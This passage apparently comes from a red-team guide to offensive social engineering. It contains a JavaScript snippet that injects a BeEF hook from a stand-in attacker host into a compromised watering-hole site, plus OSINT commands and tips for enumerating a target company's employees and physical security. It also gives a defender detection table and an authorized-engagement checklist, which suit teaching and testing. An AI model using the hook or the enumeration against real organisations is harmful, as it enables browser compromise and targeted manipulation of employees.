# offensive-social-engineering (continued - part 2)

```javascript
// BeEF hook injection on a compromised watering hole site
// Injected into the site's footer or a third-party JS include
// Targets only the victim organization's IP range

(function() {
    var targetRanges = ["203.0.113.", "198.51.100."];
    // IP check via WebRTC or server-side logic
    // If target IP matches, load BeEF hook:
    var s = document.createElement("script");
    s.src = "https://attacker-beef.com/hook.js";
    document.body.appendChild(s);
})();
```

---

## OSINT for Targeting

Effective social engineering starts with intelligence gathering. The more you know about the target, the more convincing your pretexts.

### LinkedIn and Organizational Reconnaissance

```bash
# LinkedIn scraping for employee enumeration
# Use linkedin2username for email format derivation
python3 linkedin2username.py -u user@email.com -c "TargetCorp" -s 1000

# theHarvester for multi-source OSINT
theHarvester -d targetcorp.com -b all -l 500

# Recon-ng for structured intelligence gathering
recon-ng
[recon-ng] > marketplace install all
[recon-ng] > modules load recon/companies-contacts/bing_linkedin_cache
[recon-ng] > options set SOURCE "TargetCorp"
[recon-ng] > run

# CrossLinked for LinkedIn enumeration without API
python3 crosslinked.py -f '{first}.{last}@targetcorp.com' "TargetCorp"
```

### Organizational Pattern Analysis

```text
Map the organization to identify:

  Reporting Structure:
    - Who reports to whom (LinkedIn, press releases, org charts)
    - Key decision-makers and their assistants
    - New hires (less likely to question unusual requests)

  Communication Patterns:
    - Internal tools (Slack, Teams, Zoom -- visible in job postings)
    - Vendor relationships (partner pages, case studies)
    - Email format (first.last, flast, firstl -- verify via SMTP)

  Physical Security:
    - Office locations (Google Maps, Street View for entry points)
    - Badge type (photos on social media, Glassdoor)
    - Visitor procedures (call the front desk and ask)
    - Delivery schedules (observe loading docks)

  Technology Stack:
    - Job postings reveal internal tools and infrastructure
    - DNS records, SSL certificates, Shodan results
    - GitHub/GitLab public repositories from employees
```

---

## Detection / Defender View

| Attack Vector | Detection Indicators | Defensive Countermeasure |
|---|---|---|
| Vishing | Unusual caller ID, caller requests credentials, cannot verify identity through callback | Callback verification policy, never share credentials by phone, security word system |
| Smishing | Unknown sender, URL in SMS, urgency language, mismatched sender name | SMS filtering, user awareness training, never click SMS links for corporate actions |
| Tailgating | Unfamiliar face, no visible badge, following closely through doors | Mantrap/airlock entries, security cameras, challenge culture training |
| Badge cloning | Duplicate badge reads at different locations, access outside normal hours | Multi-factor physical access (badge + PIN), anomaly detection on access logs |
| USB drops | Unknown USB device inserted, new HID device enumerated, unusual keystrokes | Disable USB ports via GPO, USB device whitelisting, endpoint detection for HID attacks |
| Watering hole | Unexpected browser exploit attempts, beacon traffic to unknown C2 | Web proxy with TLS inspection, browser isolation, network segmentation |

Defenders should implement a "trust but verify" culture: every unusual request should be verified through an independent channel, not the one the requestor provides.

---

## Engagement Cheatsheet

```text
PRE-ENGAGEMENT
  [ ] Written authorization covers all planned vectors (vishing, physical, USB)
  [ ] Legal review of jurisdiction-specific laws (recording consent, trespass)
  [ ] Rules of engagement define escalation limits and safety words
  [ ] Personas and pretexts developed and rehearsed
  [ ] Infrastructure ready: VoIP numbers, SMS gateway, cloned badges, USB devices
  [ ] Emergency contact list (client POC, legal, physical safety)

EXECUTION - REMOTE
  [ ] Vishing calls recorded (where legally permitted) with timestamps
  [ ] Smishing messages sent and tracked
  [ ] All credential captures documented immediately
  [ ] Stop criteria monitored (do not exceed authorized scope)

EXECUTION - PHYSICAL
  [ ] Carry authorization letter at all times during physical assessment
  [ ] Photograph or video evidence of access achieved (where permitted)
  [ ] Do not damage property, alarm occupants, or create safety hazards
  [ ] If challenged and pretext fails, present authorization letter immediately
  [ ] Log entry/exit times for every facility accessed

POST-ENGAGEMENT
  [ ] All planted devices (USB, O.MG cables) recovered or accounted for
  [ ] Cloned badges destroyed
  [ ] VoIP numbers and SMS accounts decommissioned
  [ ] Findings compiled: what worked, what was caught, what was missed
  [ ] Recommendations: procedural controls, awareness training, physical upgrades
```

---

## Key References

- MITRE ATT&CK T1598 -- Phishing for Information
- MITRE ATT&CK T1566 -- Phishing
- MITRE ATT&CK T1091 -- Replication Through Removable Media
- MITRE ATT&CK T1189 -- Drive-by Compromise
- Social Engineering Toolkit (SET) -- https://github.com/trustedsec/social-engineer-toolkit
- Proxmark3 -- https://github.com/RfidResearchGroup/proxmark3
- Hak5 USB Rubber Ducky -- https://docs.hak5.org/hak5-usb-rubber-ducky
- Hak5 Bash Bunny -- https://docs.hak5.org/bash-bunny
- O.MG Cable -- https://o.mg.lol
- BeEF Framework -- https://beefproject.com
- linkedin2username -- https://github.com/initstring/linkedin2username
- CrossLinked -- https://github.com/m8sec/CrossLinked
- Christopher Hadnagy, "Social Engineering: The Science of Human Hacking"
